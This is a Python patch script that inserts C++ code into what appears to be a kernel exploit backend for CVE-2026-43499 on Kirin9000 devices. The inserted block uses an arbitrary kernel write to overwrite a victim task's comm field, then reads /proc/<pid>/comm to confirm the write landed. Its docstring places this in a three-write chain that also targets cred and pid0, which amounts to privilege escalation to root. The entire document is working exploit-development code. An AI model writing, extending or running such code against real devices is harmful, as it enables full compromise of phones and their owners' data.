#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Replace the multi-read task walk with a single-write validity check.

GLK_TASK_CHECK: write a recognisable pointer into child_task+comm_off, then read
/proc/<child_pid>/comm.  If the name changed, perf's child_task really is the
victim (and the write landed); if it did not, the address is wrong.  One write
instead of the 4-6 reads the list walk needed, so the whole L5 chain stays at
3 writes (check, cred, pid0).
"""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

ANCHOR = '            /* Locate the victim\'s task_struct.'
assert ANCHOR in s

BLOCK = '''            /* Single-write validity check for perf's child_task: overwrite
             * task->comm with a pointer and read /proc/<pid>/comm back.  A
             * changed name proves both that the address is the victim's and
             * that a task-relative write can land. */
            if (std::getenv("GLK_TASK_CHECK") != nullptr) {
                char cpath[64];
                (void) snprintf(cpath, sizeof(cpath), "/proc/%d/comm",
                                static_cast<int>(pipes.child()));
                char before[64] = {0};
                int fd = open(cpath, O_RDONLY | O_CLOEXEC);
                if (fd >= 0) {
                    (void) !read(fd, before, sizeof(before) - 1);
                    close(fd);
                }
                (void) l5_write(child_task + ghostlock::profile::task_comm_off(),
                                static_cast<uintptr_t>(0xffffff8001234567ULL),
                                "L5: comm check");
                char after[64] = {0};
                fd = open(cpath, O_RDONLY | O_CLOEXEC);
                if (fd >= 0) {
                    (void) !read(fd, after, sizeof(after) - 1);
                    close(fd);
                }
                pr_info("L5 check: comm before=[%s] after=[%s] => %s\\n",
                        before, after,
                        (strncmp(before, after, sizeof(before)) == 0)
                            ? "child_task is NOT the victim"
                            : "child_task IS the victim (write landed)");
            }

'''

s = s.replace(ANCHOR, BLOCK + ANCHOR, 1)
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('GLK_TASK_CHECK added')
